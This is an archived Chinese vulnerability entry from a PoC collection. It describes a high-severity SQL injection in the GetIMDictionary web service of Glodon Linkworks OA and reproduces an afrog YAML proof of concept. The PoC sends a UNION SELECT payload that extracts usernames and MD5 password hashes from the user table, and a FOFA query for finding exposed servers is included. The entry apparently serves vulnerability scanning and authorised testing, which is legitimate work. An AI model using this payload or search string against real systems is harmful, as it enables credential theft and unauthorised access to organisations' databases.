---
title: 'glodon-linkworks-getimdirectionary-sqli: 广联达 Linkworks GetIMDictionary SQL 注入'
cve: ''
severity: 高危
type: ''
vendor: 广联达
product: 广联达Linkworks
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-getimdirectionary-sqli.yaml
biupoc_url: https://poc.biu.life/ti/D4l4BC20CxATn1cEZUHQJ4IPrme-mahzndfRnYLQQprwcgxMZyob9qNZZaZ02fI6AB3scJznFx2QV6UZUqk8jFu7LG3qKX1o5OJmyef1GH-_XHVi3MeSJND8JTD59FZ5hU8jCQ
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://stack.chaitin.com/vuldb/detail/de122734-5837-4399-886a-b6fe1fd33c5c
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BEoa%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20.md
- https://jiwo.org/ken/detail.php?id=3332
- https://developer.aliyun.com/article/1333017
- https://bbs.decoyit.com/forum.php?mod=viewthread&tid=595
---

# glodon-linkworks-getimdirectionary-sqli: 广联达 Linkworks GetIMDictionary SQL 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D4l4BC20CxATn1cEZUHQJ4IPrme-mahzndfRnYLQQprwcgxMZyob9qNZZaZ02fI6AB3scJznFx2QV6UZUqk8jFu7LG3qKX1o5OJmyef1GH-_XHVi3MeSJND8JTD59FZ5hU8jCQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：广联达Linkworks
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

广联达 Linkworks办公OA GetIMDictionary接口存在SQL注入漏洞，发送请求包后可以获取数据库中的敏感信息fofa: body="/Services/Identification/"

## PoC

```yaml
id: glodon-linkworks-getimdirectionary-sqli

info:
  name: 广联达 Linkworks GetIMDictionary SQL 注入
  author: peiqi
  severity: high
  verified: true
  description: |-
    广联达 Linkworks办公OA GetIMDictionary接口存在SQL注入漏洞，发送请求包后可以获取数据库中的敏感信息
    fofa: body="/Services/Identification/"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/广联达/广联达%20Linkworks%20GetIMDictionary%20SQL注入漏洞.html
  tags: glodon,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: POST
      path: /Webservice/IM/Config/ConfigService.asmx/GetIMDictionary
      body: key=1' UNION ALL SELECT top 1 concat(F_CODE,':',F_PWD_MD5) from T_ORG_USER --
    expression: response.status == 200 && response.body.bcontains(b'<?xml version=') && response.body.bcontains(b'value="admin:')
expression: r0()
```

独立文件：[`pocs/2025/2025_glodon-linkworks-getimdirectionary-sqli-广联达-linkworks-getimdictionary-sql-注入.yaml`](../../pocs/2025/2025_glodon-linkworks-getimdirectionary-sqli-广联达-linkworks-getimdictionary-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/glodon-linkworks-getimdirectionary-sqli.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://stack.chaitin.com/vuldb/detail/de122734-5837-4399-886a-b6fe1fd33c5c
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%B9%BF%E8%81%94%E8%BE%BEoa%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%20.md
- https://jiwo.org/ken/detail.php?id=3332
- https://developer.aliyun.com/article/1333017
- https://bbs.decoyit.com/forum.php?mod=viewthread&tid=595
